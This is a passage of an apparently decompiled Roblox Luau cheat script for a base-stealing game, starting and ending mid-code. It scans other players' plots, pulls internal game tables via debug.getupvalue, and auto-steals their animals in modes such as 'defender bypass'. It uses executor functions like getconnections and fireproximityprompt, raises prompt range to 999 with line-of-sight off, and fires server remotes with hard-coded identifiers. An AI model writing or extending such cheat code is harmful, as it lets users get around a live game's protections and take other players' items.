          while #history > 120 do
            table.remove(history, 1)
          end
        end
      end, "elapsed")
      trackConnection2(connect(heartbeat, positionHistory))
    end

    actions.isLocalOwner = function(p_370)
      if p_370 == nil then
        return false
      end
      return p_370 == localPlayer2.DisplayName or p_370 == localPlayer2.Name
    end
    state2.ownerMemo = {}
    actions.getPlotOwner = function(p_371)
      local plotSign = p_371:FindFirstChild("PlotSign")
      local v_482 = plotSign
        and plotSign:FindFirstChild("SurfaceGui")
        and plotSign.SurfaceGui:FindFirstChild("Frame")
      v_482 = v_482 and v_482:FindFirstChild("TextLabel")
      if not v_482 then
        return nil
      end
      local str_23 = v_482.Text
      if str_23 == "Empty Base" then
        return nil
      end
      local ownerMemo2 = state2.ownerMemo
      local v_483 = ownerMemo2[str_23]
      if v_483 ~= nil then
        return v_483
      end
      local displayName2
      if str_23:lower():find("your base", 1, true) then
        displayName2 = localPlayer2.DisplayName
      else
        displayName2 = str_23:gsub("'s [Bb]ase$", ""):gsub("%s+$", "")
      end
      if next(ownerMemo2) ~= nil then
        local num_32 = 0
        for k_34 in pairs(ownerMemo2) do
          num_32 += 1
          if num_32 > 64 then
            ownerMemo2 = {}
            state2.ownerMemo = ownerMemo2
            break
          end
        end
      end
      ownerMemo2[str_23] = displayName2
      return displayName2
    end
    actions.ownPlotLookup = function()
      local myPlotLocked2 = state2.myPlotLocked
      if myPlotLocked2 then
        if myPlotLocked2.Parent then
          return myPlotLocked2
        end
        local v_484 = state2
        state2.myPlotLocked = nil
        v_484.myPlots = nil
      end
      local startedAt5 = os.clock()
      if startedAt5 - (state2.myPlotScanT or 0) < 1 then
        return nil
      end
      state2.myPlotScanT = startedAt5
      for _, el_57 in ipairs(plots:GetChildren()) do
        if actions.isLocalOwner(actions.getPlotOwner(el_57)) then
          state2.myPlotLocked = el_57
          state2.myPlots = { el_57 }
          return el_57
        end
      end
      return nil
    end
    actions.ownPlotLookup = profiler:Wrap("Own plot lookup", actions.ownPlotLookup, "elapsed")
    actions._cf207 = function()
      local v_485 = actions.ownPlotLookup()
      if not v_485 then
        return {}
      end
      local myPlots2 = state2.myPlots
      if not myPlots2 or myPlots2[1] ~= v_485 then
        myPlots2 = { v_485 }
        state2.myPlots = myPlots2
      end
      return myPlots2
    end
    actions.enemyPlotLookup = function()
      local startedAt6 = os.clock()
      local enemyPlots2 = state2.enemyPlots
      if enemyPlots2 then
        enemyPlots2 = startedAt6 - (state2.enemyPlotsT or 0) < 1
      end
      if enemyPlots2 then
        return state2.enemyPlots
      end
      local myPlotLocked3 = state2.myPlotLocked
      if myPlotLocked3 and not myPlotLocked3.Parent then
        myPlotLocked3 = nil
      end
      local tbl_67 = {}
      for _, el_58 in ipairs(plots:GetChildren()) do
        if el_58 ~= myPlotLocked3 then
          local v_486 = actions.getPlotOwner(el_58)
          if v_486 ~= nil and not actions.isLocalOwner(v_486) then
            tbl_67[#tbl_67 + 1] = el_58
          end
        end
      end
      local v_487 = state2
      state2.enemyPlots = tbl_67
      v_487.enemyPlotsT = startedAt6
      return tbl_67
    end
    actions.enemyPlotLookup = profiler:Wrap("Enemy plot lookup", actions.enemyPlotLookup, "elapsed")
    actions._cf208 = function()
      for _, el_59 in ipairs(actions._cf207()) do
        local friendPanel = el_59:FindFirstChild("FriendPanel")
        friendPanel = friendPanel and friendPanel:FindFirstChild("Main")
        local v_488 = friendPanel and friendPanel:FindFirstChild("ProximityPrompt")
        if v_488 and v_488:IsA("ProximityPrompt") then
          task.spawn(actions.triggerPrompt, v_488)
        end
      end
    end
    actions._cf210 = function(podium)
      if not podium then
        return nil
      end
      local base = podium:FindFirstChild("Base")
      local spawn = base and base:FindFirstChild("Spawn")
      local attachment = spawn and spawn:FindFirstChild("PromptAttachment")
      local prompt = attachment and attachment:FindFirstChildWhichIsA("ProximityPrompt")
      if prompt and prompt.ActionText == "Steal" then
        return prompt
      end
      for _, child in ipairs((spawn or base or podium):GetDescendants()) do
        if child:IsA("ProximityPrompt") and child.ActionText == "Steal" then
          return child
        end
      end
      return nil
    end
    state2.promptCache = state2.promptCache or {}
    actions.promptLookup = function(p_373, p_374)
      local v_491 = (p_373 and p_373.Name or "?") .. "\0" .. tostring(p_374)
      local v_492 = state2.promptCache[v_491]
      if
        v_492
        and v_492.prompt
        and v_492.prompt.Parent
        and v_492.prompt.ActionText == "Steal"
        and v_492.podium.Parent
      then
        return v_492.prompt, v_492.base, v_492.podium
      end
      p_373 = p_373 and p_373:FindFirstChild("AnimalPodiums")
      local v_493 = p_373 and p_374 ~= nil and p_373:FindFirstChild(tostring(p_374))
      if not v_493 then
        state2.promptCache[v_491] = nil
        return nil, nil, nil
      end
      local base3 = v_493:FindFirstChild("Base")
      local v_494 = actions._cf210(v_493)
      state2.promptCache[v_491] = { prompt = v_494, base = base3 or v_493, podium = v_493 }
      return v_494, base3 or v_493, v_493
    end
    actions.promptLookup = profiler:Wrap("Prompt lookup", actions.promptLookup, "elapsed")
    actions.getAnimalModel = function(p_375)
      if not p_375 then
        return nil
      end
      local v_495 = p_375._part
      if v_495 and v_495.Parent then
        return v_495
      end
      local v_496 = p_375._partMissingUntil
      local v_497
      if v_496 then
        local v_498 = p_375._partMissingUntil
        v_497 = tick() < v_498
      else
        v_497 = v_496
      end
      if v_497 then
        return nil
      end
      local charModel2
      if p_375.charModel and p_375.charModel.Parent and p_375.charModel.Name == p_375.displayName then
        charModel2 = p_375.charModel
      else
        local v_499 = p_375.plot
          and p_375.plot.Parent
          and p_375.displayName
          and p_375.position
        charModel2 = nil
        if v_499 then
          local num_33 = 1e9
          local v_500 = nil
          for _, el_60 in ipairs(p_375.plot:GetChildren()) do
            if el_60:IsA("Model") and el_60.Name == p_375.displayName then
              local getGetPivot = function()
                return el_60:GetPivot().Position
              end
              local position12 = p_375.position
              local magnitude = (getGetPivot() - position12).Magnitude
              if magnitude < num_33 then
                v_500 = el_60
                num_33 = magnitude
              end
            end
          end
          local v_501 = nil
          if v_500 then
            p_375.charModel = v_500
            charModel2 = v_500
          else
            charModel2 = v_501
          end
        end
      end
      local base4
      if not charModel2 then
        if p_375.base and p_375.base.Parent then
          base4 = p_375.base
        elseif p_375.prompt and p_375.prompt.Parent then
          base4 = p_375.prompt.Parent
          if base4:IsA("Attachment") then
            base4 = base4.Parent
          end
          if not (base4 and base4.Parent) then
            base4 = charModel2
          end
        elseif p_375.model and p_375.model.Parent then
          base4 = p_375.model
        else
          base4 = charModel2
        end
      else
        base4 = charModel2
      end
      p_375._part = base4
      p_375._partMissingUntil = base4 and nil or tick() + 2
      return base4
    end
    actions._cf212 = function()
      return settings.eSPBrainrot
        or settings.autoStealBest
        or settings.autoStealNearest
        or settings.autoStealPriority
        or settings.defenderBypassGrab
        or settings.prioWindow
        or (settings.priorityKeys and #settings.priorityKeys > 0)
    end
    actions._cf213 = function()
      state2.enemyPlots = nil
      state2.enemyPlotsT = 0
      if not (state2.myPlotLocked and state2.myPlotLocked.Parent) then
        local v_502 = state2
        local v_503 = state2
        local num_34 = 0
        state2.myPlotLocked = nil
        v_502.myPlots = nil
        v_503.myPlotScanT = num_34
      end
      state2.plotOwnerVersion = (state2.plotOwnerVersion or 0) + 1
      state2.plotsRoot = nil
    end
    local flag_27, num_35, fn_117, fn_118
    do
      local function fn_121()
        local tbl_68 = {}
        if not v_464 then
          return tbl_68
        end
        local plotsRoot2 = state2.plotsRoot
        local str_24 = "table"
        if type(plotsRoot2) ~= str_24 or next(plotsRoot2) == nil then
          local function fn_119(p_376)
            if type(p_376) ~= "table" then
              return false
            end
            local num_36 = 0
            for _, el_61 in next, p_376, nil do
              if type(el_61) ~= "table" or rawget(el_61, "Channel") == nil then
                return false
              end
              num_36 += 1
              if num_36 >= 2 then
                break
              end
            end
            return num_36 > 0
          end
          local function fn_120(p_377, p_378)
            if type(p_377) ~= "function" then
              return nil
            end
            if type(debug) ~= "table" or type(debug.getupvalue) ~= "function" then
              return nil
            end
            local v_504, v_505 = debug.getupvalue(p_377, p_378)
            if type(v_504) == "table" then
              return v_504
            end
            local str_25 = "table"
            if type(v_505) == str_25 then
              return v_505
            end
            return nil
          end
          local v_506 = fn_120(rawget(v_464, "GetPlots"), 1)
          local v_507 = nil
          if not fn_119(v_506) then
            v_506 = v_507
          end
          if not v_506 then
            for idx_26 = 1, 24 do
              local v_508 = fn_120(rawget(v_464, "Start"), idx_26)
              if fn_119(v_508) then
                v_506 = v_508
                break
              end
            end
            plotsRoot2 = v_506
          else
            plotsRoot2 = v_506
          end
          state2.plotsRoot = plotsRoot2
        end
        if type(plotsRoot2) ~= "table" then
          return tbl_68
        end
        for k_35, el_62 in next, plotsRoot2, nil do
          local v_509 = type(el_62) == "table" and rawget(el_62, "Channel")
          local str_26 = "table"
          local v_510 = type(v_509) == str_26 and rawget(v_509, "CacheTable")
          if type(v_510) == "table" then
            tbl_68[tostring(k_35)] = v_510
          end
        end
        return tbl_68
      end
      actions._cf214 = function()
        state2.brDirty = true
        state2.nearestCache = nil
      end
      local function fn_122(p_379)
        local str_27 = tostring(p_379)
        if str_27 == "OG" then
          return 3
        end
        if str_27 == "Secret" then
          return 2
        end
        return 1
      end
      actions.scanner = function()
        state2.animalMeta = state2.animalMeta or {}
        if (state2.animalMetaN or 0) > 400 then
          state2.animalMeta = {}
          state2.animalMetaN = 0
        end
        local tbl_69 = {}
        local v_511 = fn_121()
        for _, el_63 in ipairs(actions.enemyPlotLookup()) do
          local function fn_123()
            local v_512 = v_511[el_63.Name]
            local v_513 = v_512 and rawget(v_512, "AnimalList")
            if typeof(v_513) ~= "table" then
              return
            end
            for k_36, el_64 in next, v_513, nil do
              if typeof(el_64) == "table" and el_64.Index then
                local v_514, v_515, v_516 = actions.promptLookup(el_63, k_36)
                if v_514 and v_514.Parent then
                  local v_517 = tostring(el_64.Index)
                    .. ":"
                    .. tostring(el_64.Mutation)
                    .. ":"
                    .. (el_64.Traits and table.concat(el_64.Traits, ",") or "")
                  local rec_17 = state2.animalMeta[v_517]
                  if not rec_17 then
                    local v_518 = rec_16 and rec_16.AnimalsData[el_64.Index]
                    local v_519 = fn_105(el_64.Index, el_64.Mutation, el_64.Traits)
                    rec_17 = {
                      displayName = v_518 and v_518.DisplayName or tostring(el_64.Index),
                      rarity = v_518 and v_518.Rarity,
                      num = v_519,
                      price = v_518 and tonumber(v_518.Price) or 0,
                      gen = "$"
                        .. (rec_16 and rec_16.NumberUtils:ToString(v_519) or tostring(
                          v_519
                        ))
                        .. "/s",
                    }
                    state2.animalMeta[v_517] = rec_17
                    state2.animalMetaN = (state2.animalMetaN or 0) + 1
                  end
                  tbl_69[#tbl_69 + 1] = {
                    displayName = rec_17.displayName,
                    gen = rec_17.gen,
                    num = rec_17.num,
                    rarity = rec_17.rarity,
                    price = rec_17.price or 0,
                    index = el_64.Index,
                    mutation = el_64.Mutation,
                    traits = el_64.Traits,
                    plot = el_63,
                    position = v_514.Parent.WorldPosition,
                    prompt = v_514,
                    model = v_516,
                    base = v_515,
                    slot = tostring(k_36),
                  }
                end
              end
            end
          end
          pcall(fn_123)
        end
        table.sort(tbl_69, function(p_380, p_381)
          local v_520 = fn_122(p_380.rarity)
          local v_521 = fn_122(p_381.rarity)
          if v_520 ~= v_521 then
            return v_520 > v_521
          end
          local v_522 = p_380.price or 0
          local v_523 = p_381.price or 0
          if v_522 ~= v_523 then
            return v_522 > v_523
          end
          return (p_380.num or 0) > (p_381.num or 0)
        end)
        return tbl_69
      end
      actions.scanner = profiler:Wrap("Scanner", actions.scanner, "elapsed")
      actions.myBaseScanner = function()
        local out, count = {}, 0
        local plot = actions.ownPlotLookup and actions.ownPlotLookup()
        if not plot then
          return 0, ""
        end
        local plotsCache = fn_121()
        local cache = plotsCache[plot.Name]
        local animalList = cache and rawget(cache, "AnimalList")
        if typeof(animalList) == "table" then
          for slotKey, animal in next, animalList, nil do
            if typeof(animal) == "table" and animal.Index then
              count += 1
              local meta = rec_16 and rec_16.AnimalsData and rec_16.AnimalsData[animal.Index]
              local disp = meta and meta.DisplayName or tostring(animal.Index)
              local okNum, num = pcall(fn_105, animal.Index, animal.Mutation, animal.Traits)
              local genStr = ""
              if okNum and num then
                genStr = "$" .. (rec_16 and rec_16.NumberUtils and rec_16.NumberUtils:ToString(num) or tostring(num)) .. "/s"
              end
              local line = string.format("[Slot %s] %s", tostring(slotKey), disp)
              if genStr ~= "" then
                line = line .. " | " .. genStr
              end
              if animal.Mutation and tostring(animal.Mutation) ~= "" then
                line = line .. " | Mut: " .. tostring(animal.Mutation)
              end
              if type(animal.Traits) == "table" and #animal.Traits > 0 then
                line = line .. " | Traits: " .. table.concat(animal.Traits, ", ")
              end
              table.insert(out, { s = tonumber(slotKey) or 999, txt = line })
            end
          end
        end
        table.sort(out, function(a, b) return a.s < b.s end)
        local lines = {}
        for _, v in ipairs(out) do table.insert(lines, v.txt) end
        return count, table.concat(lines, "\n")
      end
      local tbl_70 = {}
      actions._cf215 = function()
        tbl_70 = {}
        local v_524 = ipairs
        local v_525 = settings.eSPRarities or {}
        for _, el_65 in v_524(v_525) do
          local flag_28 = true
          tbl_70[tostring(el_65)] = flag_28
        end
      end
      actions._cf215()
      actions._cf216 = function(p_382)
        return p_382.rarity and tbl_70[tostring(p_382.rarity)] == true
      end
      actions._cf217 = function(p_383)
        return tostring(p_383.plot and p_383.plot.Name) .. "|" .. tostring(p_383.slot)
      end
      actions._cf218 = function(p_384)
        return p_384 and state2.priorityRanks[actions._cf217(p_384)] or nil
      end
      actions.isPriorityAnimal = function(p_385)
        return actions._cf218(p_385) ~= nil
      end
      actions._cf220 = function()
        state2.priorityRanks = {}
        for k_37, el_66 in ipairs(settings.priorityKeys) do
          state2.priorityRanks[el_66] = k_37
        end
        state2.priorityVersion = (state2.priorityVersion or 0) + 1
        state2.nearestCache = nil
      end
      actions.rebuildPriorityRanks = function()
        actions._cf220()
        if actions.refreshPriorityTracers then
          actions.refreshPriorityTracers()
        end
        if persistState then
          persistState()
        end
      end
      config2._priorityChanged = actions._cf220
      actions._cf220()
      actions._cf222 = function(p_386)
        return p_386
          and p_386.plot
          and p_386.plot.Parent
          and p_386.prompt
          and p_386.prompt.Parent
          and p_386.prompt.Enabled
          and p_386.prompt.ActionText == "Steal"
          and actions.getAnimalModel(p_386) ~= nil
      end
      actions._cf223 = function(p_387)
        local v_526 = fn_121()
        local num_37 = 0
        for _, el_67 in ipairs(actions._cf207()) do
          local v_527 = v_526[el_67.Name]
          local v_528 = v_527 and rawget(v_527, "AnimalList")
          if type(v_528) == "table" then
            for _, el_68 in pairs(v_528) do
              local v_529 = type(el_68) == "table"
                and el_68.Index == p_387.index
                and el_68.Mutation == p_387.mutation
              if v_529 then
                v_529 = table.concat(el_68.Traits or {}, ",")
                  == table.concat(p_387.traits or {}, ",")
              end
              if v_529 then
                num_37 += 1
              end
            end
          end
        end
        return num_37
      end
      actions._cf224 = function()
        return state2.brainrots[1]
      end
      flag_27 = false
      num_35 = 0
      actions._cf225 = function()
        local v_530 = not flag_27
        local v_531
        if v_530 then
          v_531 = settings.autoStealBest
            or settings.autoStealNearest
            or settings.autoStealPriority
            or settings.defenderBypassGrab
            or settings.publicMethodGrab
        else
          v_531 = v_530
        end
        return v_531
      end
      actions.nearestTargeting = function(priorityOnly)
        if priorityOnly then
          local rank = math.huge
          local selected
          for _, animal in ipairs(state2.brainrots or {}) do
            local priority = actions._cf218(animal)
            if priority and priority < rank and actions._cf222(animal) then
              rank = priority
              selected = animal
            end
          end
          return selected
        end
        local root = actions.getCharacterRoot()
        if not root then
          return nil
        end
        local now = os.clock()
        local cache = state2.nearestCache
        local saved = cache and cache[0]
        if
          saved
          and saved.best
          and now - saved.t < 0.04
          and (saved.pos - root.Position).Magnitude < 0.25
          and actions._cf222(saved.best)
        then
          return saved.best
        end
        local distance = math.huge
        local selected
        for _, animal in ipairs(state2.brainrots or {}) do
          if actions._cf222(animal) then
            local model = actions.getAnimalModel(animal)
            local ok, transform = pcall(function()
              return model:GetPivot()
            end)
            if ok and transform then
              local current = (root.Position - transform.Position).Magnitude
              if current < distance then
                distance = current
                selected = animal
              end
            end
          end
        end
        state2.nearestCache = state2.nearestCache or {}
        state2.nearestCache[0] = { best = selected, t = now, pos = root.Position }
        return selected
      end
      actions.nearestTargeting = profiler:Wrap("Nearest targeting", actions.nearestTargeting, "elapsed")
      setmetatable({}, { __mode = "k" })
      local v_541 = setmetatable({}, { __mode = "k" })
      local function fn_124()
        return settings.semiHold
      end
      actions.resolvePromptCallbacks = function(prompt)
        if not prompt or not prompt.Parent then
          return nil
        end
        prompt.MaxActivationDistance = 999
        prompt.RequiresLineOfSight = false
        local result = { hold = {}, trigger = {} }
        local function collect(signal, output)
          if type(getconnections) ~= "function" then
            return
          end
          local ok, connections = pcall(getconnections, signal)
          if not ok or type(connections) ~= "table" then
            return
          end
          for _, connection in ipairs(connections) do
            local readable, callback = pcall(function()
              return connection.Function
            end)
            if readable and type(callback) == "function" then
              output[#output + 1] = function()
                return callback(localPlayer2)
              end
            end
          end
        end
        collect(prompt.PromptButtonHoldBegan, result.hold)
        collect(prompt.Triggered, result.trigger)
        if #result.hold == 0 then
          result.hold[1] = function()
            if prompt.Parent then
              prompt:InputHoldBegin()
            end
          end
        end
        if #result.trigger == 0 then
          result.trigger[1] = function()
            if not prompt.Parent then
              return
            end
            if actions.classifyDeliveryPrompt then
              actions.classifyDeliveryPrompt(prompt, localPlayer2)
            end
            if type(fireproximityprompt) == "function" then
              fireproximityprompt(prompt, 0)
            else
              prompt:InputHoldEnd()
            end
          end
        end
        return result
      end
      actions.triggerPrompt = function(instance9)
        if not (instance9 and instance9.Parent) then
          return false
        end
        if actions.classifyDeliveryPrompt then
          actions.classifyDeliveryPrompt(instance9, localPlayer2)
        end
        fireproximityprompt(instance9)
        return true
      end
      actions._cf227 = function(prompt)
        return prompt ~= nil
          and prompt.Parent ~= nil
          and prompt.Enabled
          and fn_117(prompt)
          and prompt:IsDescendantOf(world2)
      end
      actions.getAutoStealMode = function()
        if settings.defenderBypassGrab then
          return "defender"
        end
        if settings.publicMethodGrab then
          return "public"
        end
        if settings.autoStealPriority then
          return "priority"
        end
        if settings.autoStealBest then
          return "best"
        end
        if settings.autoStealNearest then
          return "nearest"
        end
        return nil
      end
      actions.targetSelection = function()
        local mode = actions.getAutoStealMode()
        -- When Priority is enabled it restricts targeting to priority animals ONLY, even
        -- if the active grab method is public/bypass. So with Priority + Public/Bypass on,
        -- the method only ever grabs priority targets and never falls back to grabbing
        -- ordinary public/bypass targets. Returns nil when no priority target exists.
        if settings.autoStealPriority then
          return actions.nearestTargeting(true)
        end
        if mode == "priority" then
          return actions.nearestTargeting(true)
        end
        if mode == "best" then
          for _, animal in ipairs(state2.brainrots or {}) do
            if actions._cf222(animal) then
              return animal
            end
          end
          return nil
        end
        if mode == "nearest" then
          return actions.nearestTargeting(false)
        end
        if mode == "defender" or mode == "public" then
          return actions._cf228()
        end
        return nil
      end
      actions.targetSelection = profiler:Wrap("Target selection", actions.targetSelection, "elapsed")
      actions.setAutoGrab = function(enabled)
        settings.quickGrab = enabled == true
        if not settings.quickGrab then
          state2.grabProgress = nil
        end
        if not enabled or state2.qgHooked then
          return
        end
        state2.qgHooked = true
        local prompts = services.ProximityPromptService
        local qgFiring = setmetatable({}, { __mode = "k" })
        trackConnection2(prompts.PromptButtonHoldBegan:Connect(function(prompt, player)
          if not running2 or not settings.quickGrab or player and player ~= localPlayer2 then
            return
          end
          if qgFiring[prompt] then
            return
          end
          local action = prompt.ActionText
          if
            action ~= "Grab"
            and action ~= "Place"
            and action ~= "Toggle"
            and action ~= "Purchase"
            and action ~= "Steal"
          then
            return
          end
          local duration = tonumber(prompt.HoldDuration) or 0
          if duration <= 0 then
            state2.grabProgress = nil
            return
          end
          if action ~= "Steal" then
            qgFiring[prompt] = true
            state2.grabProgress = nil
            task.spawn(function()
              pcall(function()
                if not (prompt and prompt.Parent and prompt.Enabled) then
                  return
                end
                if type(fireproximityprompt) == "function" then
                  fireproximityprompt(prompt, 0)
                else
                  local origDuration = prompt.HoldDuration
                  prompt.HoldDuration = 0
                  prompt:InputHoldEnd()
                  task.defer(function()
                    if prompt.Parent then
                      prompt.HoldDuration = origDuration
                    end
                  end)
                end
              end)
              task.delay(0.15, function()
                qgFiring[prompt] = nil
              end)
            end)
            return
          end
          state2.grabProgress =
            { prompt = prompt, startedAt = os.clock(), duration = duration, label = action }
        end))
        trackConnection2(prompts.PromptButtonHoldEnded:Connect(function(prompt, player)
          if player and player ~= localPlayer2 then
            return
          end
          if state2.grabProgress and state2.grabProgress.prompt == prompt then
            state2.grabProgress = nil
          end
        end))
        trackConnection2(prompts.PromptTriggered:Connect(function(prompt, player)
          if player and player ~= localPlayer2 then
            return
          end
          if state2.grabProgress and state2.grabProgress.prompt == prompt then
            state2.grabProgress = nil
          end
        end))
      end
      actions._cf229 = function(p_389)
        local v_542 = not p_389.confirmed or localPlayer2.Character ~= p_389.char
        local v_543
        if v_542 then
          v_543 = v_542
        else
          local owned2 = p_389.owned
          v_543 = actions._cf223(p_389.target) <= owned2
        end
        if v_543 then
          return false
        end
        local v_544 = state2.priorityRanks[p_389.key]
        if not v_544 then
          return false
        end
        table.remove(settings.priorityKeys, v_544)
        actions.rebuildPriorityRanks()
        actions._cf214()
        return true
      end
      fn_117 = function(p_390)
        if p_390 then
          p_390 = p_390.ActionText == "Steal"
            or p_390.Name == "Steal"
            or p_390:GetAttribute("State") == "Steal"
        end
        return p_390
      end
      fn_118 = function(target7)
        target7 = target7 and target7.Parent
        if not target7 then
          return nil
        end
        if target7:IsA("Attachment") then
          return target7.WorldPosition
        end
        if target7:IsA("BasePart") then
          return target7.Position
        end
        if target7:IsA("Model") and target7.PrimaryPart then
          return target7.PrimaryPart.Position
        end
        return nil
      end
      local tbl_71 = {}
      local flag_29 = false
      local onS28 = function(p_391)
        if p_391:IsA("ProximityPrompt") and not tbl_71[p_391] then
          tbl_71[p_391] = { prompt = p_391 }
        end
      end
      actions._cf228 = function()
        if not flag_29 then
          flag_29 = true
          trackConnection2(world2.DescendantAdded:Connect(onS28))
          trackConnection2(world2.DescendantRemoving:Connect(function(p_392)
            tbl_71[p_392] = nil
          end))
          for _, el_71 in ipairs(world2:GetDescendants()) do
            onS28(el_71)
          end
        end
        local v_545 = actions.getCharacterRoot()
        if not v_545 then
          return nil
        end
        local huge4 = math.huge
        local v_546 = nil
        for k_38, el_72 in pairs(tbl_71) do
          if k_38.Enabled and fn_117(k_38) and k_38:IsDescendantOf(world2) then
            local v_547 = fn_118(k_38)
            if v_547 then
              local magnitude3 = (v_545.Position - v_547).Magnitude
              if magnitude3 <= huge4 then
                huge4 = magnitude3
                v_546 = el_72
              end
            end
          end
        end
        if v_546 then
          v_546.displayName = v_546.prompt.ObjectText ~= "" and v_546.prompt.ObjectText or "Brainrot"
        end
        return v_546
      end
      actions._cf230 = function()
        local v_548 = localPlayer2:GetAttribute("BlockTools") == true
        if v_548 and (not state2.gummyObserved or state2.gummyChar ~= localPlayer2.Character) then
          state2.gummyUntil = os.clock() + 3.05
          state2.gummyChar = localPlayer2.Character
        end
        state2.gummyObserved = v_548
      end
      actions._cf231 = function()
        if state2.gummyChar ~= localPlayer2.Character then
          return 0
        end

        return math.max(0, (state2.gummyUntil or 0) - os.clock())
      end
      trackConnection2(localPlayer2:GetAttributeChangedSignal("BlockTools"):Connect(actions._cf230))
      actions._cf230()
      actions._cf232 = function()
        return math.max(
          0,
          math.max(state2.ragUntil or 0, localPlayer2:GetAttribute("RagdollEndTime") or 0)
            - world2:GetServerTimeNow()
        )
      end
      actions._cf233 = function(p_393)
        if actions._cf232() > 0 then
          return true
        end
        if localPlayer2:GetAttribute("Ragdoll") == true then
          return true
        end
        local v_549 = p_393:GetState()
        if
          v_549 == Enum.HumanoidStateType.Physics
          or v_549 == Enum.HumanoidStateType.Ragdoll
          or v_549 == Enum.HumanoidStateType.FallingDown
        then
          return true
        end
        return actions._cf234 and actions._cf234() or false
      end
      actions.holdAutoStealPrompt = function(prompt, mode)
        if not prompt or not prompt.Parent or not prompt.Enabled then
          return false
        end
        if mode ~= "priority" and mode ~= "best" and mode ~= "nearest" then
          return false
        end
        if state2.nativeStealProgress then
          return false
        end
        local character = localPlayer2.Character
        local function distance()
          local root = actions.getCharacterRoot()
          local position = fn_118(prompt)
          return root and position and (root.Position - position).Magnitude or math.huge
        end
        if distance() > 999 then
          return false
        end
        local function valid()
          if
            not running2
            or not actions._cf225()
            or actions.getAutoStealMode() ~= mode
            or localPlayer2.Character ~= character
            or not prompt.Parent
          then
            return false
          end
          return true
        end
        local function ragdollEnd()
          local playerEnd = localPlayer2:GetAttribute("RagdollEndTime")
          local characterEnd = character and character:GetAttribute("RagdollEndTime")
          playerEnd = type(playerEnd) == "number" and playerEnd == playerEnd and playerEnd or 0
          characterEnd = type(characterEnd) == "number" and characterEnd == characterEnd and characterEnd or 0
          return math.max(playerEnd, characterEnd)
        end
        local function ragdollRemaining()
          return math.max(0, ragdollEnd() - world2:GetServerTimeNow())
        end
        while valid() and ragdollRemaining() > 1.3 do
          task.wait(0.01)
        end
        if not valid() then
          return false
        end
        local callbacks = { hold = {}, trigger = {}, holdEnd = {} }
        local function collect(signal, output)
          if type(getconnections) ~= "function" then
            return
          end
          local ok, list = pcall(getconnections, signal)
          if not ok or type(list) ~= "table" then
            return
          end
          for _, connection in ipairs(list) do
            local readable, callback = pcall(function()
              return connection.Function
            end)
            if readable and type(callback) == "function" then
              output[#output + 1] = callback
            end
          end
        end
        collect(prompt.PromptButtonHoldBegan, callbacks.hold)
        collect(prompt.Triggered, callbacks.trigger)
        collect(prompt.PromptButtonHoldEnded, callbacks.holdEnd)
        local originalMax = prompt.MaxActivationDistance
        local originalLineOfSight = prompt.RequiresLineOfSight
        local operation =
          { prompt = prompt, startedAt = os.clock(), duration = 1.52, mode = mode, waitUntil = 0 }
        state2.nativeStealProgress = operation
        local holding = false
        local nativeHolding = false
        local lastRetarget = 0
        --// Nearest target: dynamically re-acquire closest target
        local function beginHold()
          holding = true
          if #callbacks.hold > 0 then
            for _, callback in ipairs(callbacks.hold) do
              task.spawn(callback, localPlayer2)
            end
          else
            local stealStartRemote = tbl_55 and tbl_55.get and tbl_55.get("9fa05fe7-a2e5-4c18-b7da-e0be9d86b8ed")
            if stealStartRemote then
              pcall(function()
                local t = world2:GetServerTimeNow() + 79
                stealStartRemote:FireServer(t, "94fa9dee-cfa2-4cc2-ac2a-0659e5169fac")
                stealStartRemote:FireServer(t, "173cd914-bfdd-4c77-80bc-86864bd1ecb4")
              end)
            end
            nativeHolding = true
            prompt:InputHoldBegin()
          end
        end
        local function retarget()
          if mode ~= "nearest" then
            return false
          end
          local now = os.clock()
          if now - lastRetarget < 0.12 then
            return false
          end
          lastRetarget = now
          local best = actions.targetSelection()
          local newPrompt = best and best.prompt
          if not newPrompt or newPrompt == prompt or not newPrompt.Parent or not newPrompt.Enabled then
            return false
          end
          local root = actions.getCharacterRoot()
          local newPos = fn_118(newPrompt)
          if not root or not newPos then
            return false
          end
          local newDist = (root.Position - newPos).Magnitude
          if newDist > 999 or newDist >= distance() - 1 then
            return false
          end
          for _, callback in ipairs(callbacks.holdEnd) do
            pcall(callback, localPlayer2)
          end
          if nativeHolding then
            nativeHolding = false
            pcall(function()
              prompt:InputHoldEnd()
            end)
          end
          prompt = newPrompt
          operation.prompt = newPrompt
          callbacks = { hold = {}, trigger = {}, holdEnd = {} }
          collect(prompt.PromptButtonHoldBegan, callbacks.hold)
          collect(prompt.Triggered, callbacks.trigger)
          collect(prompt.PromptButtonHoldEnded, callbacks.holdEnd)
          if state2.steal and state2.steal.active then
            state2.steal.name = best.displayName or state2.steal.name
          end
          beginHold()
          return true
        end
        --// Grab loop synced with prompt duration and range
        local HOLD_DURATION = 1.52
        local TOTAL_DURATION = 2.4
        local cycle = 0
        local function restartCycle()
          cycle = 0
          operation.startedAt = os.clock()
          operation.waitUntil = operation.startedAt + TOTAL_DURATION
        end
        local ok, result = pcall(function()
          if #callbacks.trigger == 0 then
            prompt.MaxActivationDistance = 999
            prompt.RequiresLineOfSight = false
          end
          restartCycle()
          beginHold()
          while valid() do
            local dt = runService3.Heartbeat:Wait()
            if not valid() or not prompt.Enabled or distance() > 999 then
              return false
            end
            retarget() -- nearest : change de cible dès qu'un autre brainrot est plus proche (throttled)
            cycle += dt
            if cycle < HOLD_DURATION then
              --// Hold phase
            elseif cycle < TOTAL_DURATION then
              --// Ready phase: trigger within range
              if distance() <= 9.8 then
                if
                  (settings.autoGiantPotion or settings._c0ce5e59534c)
                  and (not actions.canUseStealTech or actions.canUseStealTech(prompt))
                then
                  if settings._c0ce5e59534c and localPlayer2:GetAttribute("Stealing") == nil then
                    actions.ragdollAction()
                  elseif settings.autoGiantPotion and localPlayer2:GetAttribute("GiantPotion") == nil then
                    actions._cf235()
                    task.wait(0.08)
                  end
                  if not valid() or not prompt.Parent then
                    return false
                  end
                end
                if #callbacks.trigger > 0 then
                  if actions.classifyDeliveryPrompt then
                    actions.classifyDeliveryPrompt(prompt, localPlayer2)
                  end
                  for _, callback in ipairs(callbacks.trigger) do
                    task.spawn(callback, localPlayer2)
                  end
                  return true
                elseif type(fireproximityprompt) == "function" then
                  if actions.classifyDeliveryPrompt then
                    actions.classifyDeliveryPrompt(prompt, localPlayer2)
                  end
                  fireproximityprompt(prompt, 0)
                  return true
                end
                return false
              end
            else
              --// Cycle timeout: restart hold
              restartCycle()
              if nativeHolding then
                nativeHolding = false
                pcall(function()
                  prompt:InputHoldEnd()
                end)
              end
              beginHold()
            end
          end
          return false
        end)
        if holding then
          for _, callback in ipairs(callbacks.holdEnd) do
